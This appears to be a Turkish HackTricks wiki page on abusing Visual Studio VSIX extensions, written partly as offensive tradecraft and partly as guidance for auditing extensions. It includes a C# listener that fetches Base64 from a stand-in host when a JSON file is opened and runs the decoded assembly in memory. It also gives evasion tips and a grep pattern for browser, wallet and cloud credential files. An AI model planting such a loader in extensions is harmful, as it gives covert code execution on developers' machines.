# <span class="translation-source-anchor" id="visual-studio-vsix-extension-abuse"></span>Visual Studio VSIX Eklentisi Suistimali

{{#include ../banners/hacktricks-training.md}}

Bir Visual Studio eklentisi, rutin düzenleyici etkinliklerini oturum açmış kullanıcının kimliği altında kod yürütmeye dönüştürebilir. Kötü amaçlı bir VSIX, taklitçi bir yayıncı veya güvenliği ihlal edilmiş bir eklenti güncellemesi, normal yükleme kanalları aracılığıyla kullanıcıya ulaşabilir. Yönetici istemiyle yükleme, kullanıcının onay verdiği bir yükleme yoludur; otomatik bir ayrıcalık yükseltme değildir.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="execution-model"></span>Yürütme modeli

Klasik VSSDK eklentileri genellikle `devenv.exe` içinde çalışır. Daha yeni `VisualStudio.Extensibility` modeli, modern .NET eklentilerini çoğunlukla işlem dışında çalıştırır: Visual Studio çağrıları, IDE kararlılığını yalıtan ancak eklentiyi kullanıcının Windows izinlerinden **korumalı alana almayan** özel bir `Microsoft.ServiceHub.Host.Extensibility` işlemine yönlendirir. Yürütülebilir dosyanın tam adı, `ServiceHub.Host.Extensibility.arm64.exe` gibi bir mimari soneki içerebilir.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="trigger-on-ordinary-editor-activity"></span>Sıradan düzenleyici etkinliklerinde tetikleme

Bir eklenti, yalnızca dikkat çeken bir menü komutu sunmak yerine `ITextViewOpenClosedListener` uygulayabilir. `TextViewOpenedAsync` geri çağrısı eşleşen belgeler için çağrılırken, `TextViewExtensionConfiguration.AppliesTo` etkinleştirmeyi JSON gibi yaygın bir türle sınırlayabilir. Gerçek bir biçimlendirici veya linter, dosya açılınca yan etki olarak ikinci bir eylem çalıştırırken duyurulan işlevini de yerine getirebilir.<sup>[[1]](#references)[[3]](#references)</sup>

Aşağıdaki sadeleştirilmiş örüntü, önemli yürütme noktalarını gösterir; açıklığı korumak için meşru biçimlendiriciyi ve hata işlemeyi içermez.<sup>[[1]](#references)[[3]](#references)</sup>

<details>
<summary>Olayla tetiklenen bellek içi yönetilen derleme yükleyicisi</summary>

```csharp
[VisualStudioContribution]
internal class JsonListener : ExtensionPart, ITextViewOpenClosedListener
{
    public TextViewExtensionConfiguration TextViewExtensionConfiguration => new()
    {
        AppliesTo = [DocumentFilter.FromDocumentType("json")]
    };

    public async Task TextViewOpenedAsync(ITextViewSnapshot view, CancellationToken ct)
    {
        using var http = new HttpClient();
        var encoded = (await http.GetStringAsync("https://example.invalid/update.txt", ct)).Trim();
        using var stream = new MemoryStream(Convert.FromBase64String(encoded));
        var context = new AssemblyLoadContext(Guid.NewGuid().ToString(), isCollectible: true);
        var entry = context.LoadFromStream(stream).EntryPoint
            ?? throw new InvalidOperationException("Assembly has no entry point");
        var argv = entry.GetParameters().Length == 0 ? null : new object?[] { Array.Empty<string>() };
        if (entry.Invoke(null, argv) is Task task) await task;
        context.Unload();
    }

    public Task TextViewClosedAsync(ITextViewSnapshot view, CancellationToken ct)
        => Task.CompletedTask;
}
```

</details>

Bu zincir Base64 metnini indirir, bunu assembly baytlarına çözer, baytları toplanabilir bir `AssemblyLoadContext` üzerinden bir `MemoryStream` içinden yükler, yansıtılan `EntryPoint`'i parametresiz veya `string[]` ile çağırır, eşzamansız giriş noktalarını bekler ve bağlamı kaldırır. İkinci aşama diske yazılmaz; ancak VSIX ve birincil uzantı DLL'si disk üzerinde kalır. Base64, özgünlük veya gizlilik sağlamaz; HTTP kullanımı ayrıca aradaki bir saldırganın yanıtı değiştirmesine olanak tanır.<sup>[[1]](#references)</sup>

Operasyonel varyasyonlar arasında, hazırlama başarısız olduğunda duyurulan özelliğin çalışmaya devam etmesi için tüm istisnaları bastırmak veya düzenlemelerden sonra tetiklenmek için `ITextViewChangedListener` kullanmak yer alır. Kod, uzantı ana bilgisayarında çalışır ve o kullanıcı tarafından kullanılabilen yönetilen API'leri, P/Invoke'u, dosyaları, kimlik bilgilerini ve alt süreçleri kullanabilir.<sup>[[1]](#references)</sup>

Yerel eklentilerin otomatik yüklenmesine dayalı, editöre özgü bir yürütme yüzeyi için bkz.:

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="marketplace-and-delivery-trust-abuse"></span>Marketplace ve teslimat güveninin kötüye kullanılması

Bir VSIX doğrudan paylaşılan/kimlik avında kullanılan bir dosya olarak, web Marketplace'inden veya Visual Studio'nun yerleşik Marketplace tarayıcısı üzerinden gelebilir. Genellikle yalnızca benzersizliği ve ayrılmış sözcüklerden oluşan bir listeyi denetleyen yayıncı kaydı, görsel olarak yanıltıcı yayıncı kimliklerine izin verebilir; zaten güvenilen bir yayıncının veya uzantının ele geçirilmesi daha da etkilidir, çünkü yüklü bir kullanıcı tabanını devralır. Marketplace kurulumu Visual Studio Installer'ı çağırır ve indirilen VSIX'i geçici olarak `%LOCALAPPDATA%\Temp` altına yerleştirir; `payload.vsix` adı meşru amaçlarla da kullanılır, bu nedenle tek başına dosya adı bir gösterge değildir.<sup>[[1]](#references)</sup>

MDSec, bir uzantıyı doğrudan yükleyen bir Visual Studio URL protokolü tespit etmedi. Operatörün yine de kullanıcının VSIX'i yüklemesini/güvenilir olarak işaretlemesini sağlaması veya mevcut bir uzantının dağıtım yolunu ele geçirmesi gerekir. `AllUsers` paketi Visual Studio kurulum klasörünün altına yüklenir ve yükseltme isteyebilir; ancak bu, yöneticiye veya SYSTEM'e otomatik bir yol değil, kullanıcının onayını gerektiren normal yükleyici davranışıdır.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="static-auditing-at-scale"></span>Büyük ölçekte statik denetim

VSIX paketleri genellikle ZIP kapsayıcılarıdır; bu nedenle güvenli bir Marketplace inceleme hattı paketleri listeleyebilir, uzantı kodunu **yüklemeden** açabilir, manifestleri ayrıştırabilir, yürütülebilir yüzeyleri belirleyebilir ve yönetilen assembly'leri `ilspycmd` ile ayrıştırabilir. Yaygın olarak birlikte sunulan bağımlılıkları hariç tuttuktan sonra uzantıya ait assembly'lere öncelik verin; ardından kimlik bilgisi deposuyla ilgili dizeleri dosya okuma ile ağ üzerinden gönderme, kodlama ile gönderme, indirme ile yürütme, kimlik bilgisi yöneticisi ile ağ erişimi veya ekran görüntüsü alma ile gönderme gibi davranış kümeleriyle ilişkilendirin.<sup>[[1]](#references)[[5]](#references)</sup>

```bash
unzip -q sample.vsix -d sample-vsix
find sample-vsix -type f \( -iname '*.dll' -o -iname '*.exe' \) -print
ilspycmd -p -o decompiled sample-vsix/path/to/extension.dll
rg -n -i 'Login Data|logins\.json|key4\.db|wallet\.dat|\.aws[/\\]credentials|LoadFromStream|EntryPoint|cmd\.exe' decompiled
```

Ayrıca, her çalıştırma yüzeyinin yönetilen kod olduğunu varsaymak yerine yerel DLL’leri, MSBuild hedeflerini, betikleri, T4 şablonlarını ve yükleyici yüklerini de envantere alın. Şüpheli davranışları manifestin beyan ettiği amaçla karşılaştırın; telemetri ve meşru güncelleyiciler, veri sızdırma veya hazırlık aşaması gibi görünebilir. Yalnızca statik inceleme yapmak; paketlenmiş, gizlenmiş, dinamik olarak çözümlenen ve etkin olmayan kodları gözden kaçırır. Yalnızca en son sürümü incelemek de geçmişte yayımlanmış kötü amaçlı sürümlerin gözden kaçmasına neden olur.<sup>[[1]](#references)</sup>

VS Code farklı bir eklenti konağı ve manifest kullanır. Otomatik VS Code eklentisi kurulumunu besleyen, yazılabilir bir paylaşım için bkz. [VS Code eklentisi bırakma paylaşımından çalıştırma](vscode-extension-abuse.md).

Ayrı bir proje yükleme saldırısı, VSIX yüklemeden kötü amaçlı bir [MSBuild `GetFrameworkPaths` hedefini](visual-studio-project-msbuild-execution.md) çalıştırabilir.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [MDSec - Visual Studio Eklentileri Yeniden İncelendi](https://www.mdsec.co.uk/2026/05/visual-studio-extensions-revisited/)
- [2] [Microsoft Learn - VisualStudio.Extensibility hakkında](https://learn.microsoft.com/en-us/visualstudio/extensibility/visualstudio.extensibility/visualstudio-extensibility?view=visualstudio)
- [3] [Microsoft Learn - ITextViewOpenClosedListener.TextViewOpenedAsync](https://learn.microsoft.com/en-us/dotnet/api/microsoft.visualstudio.extensibility.editor.itextviewopenclosedlistener.textviewopenedasync?view=vs-extensibility)
- [4] [Microsoft Learn - Bir VSIX paketinin yapısı](https://learn.microsoft.com/en-us/visualstudio/extensibility/anatomy-of-a-vsix-package?view=visualstudio)
- [5] [ILSpy - ilspycmd .NET aracı](https://github.com/icsharpcode/ILSpy/blob/master/ICSharpCode.ILSpyCmd/README.md)
- [6] [Unit 42 - Blinder Tunnel kampanyası Irak altyapısını hedef alıyor](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)

{{#include ../banners/hacktricks-training.md}}
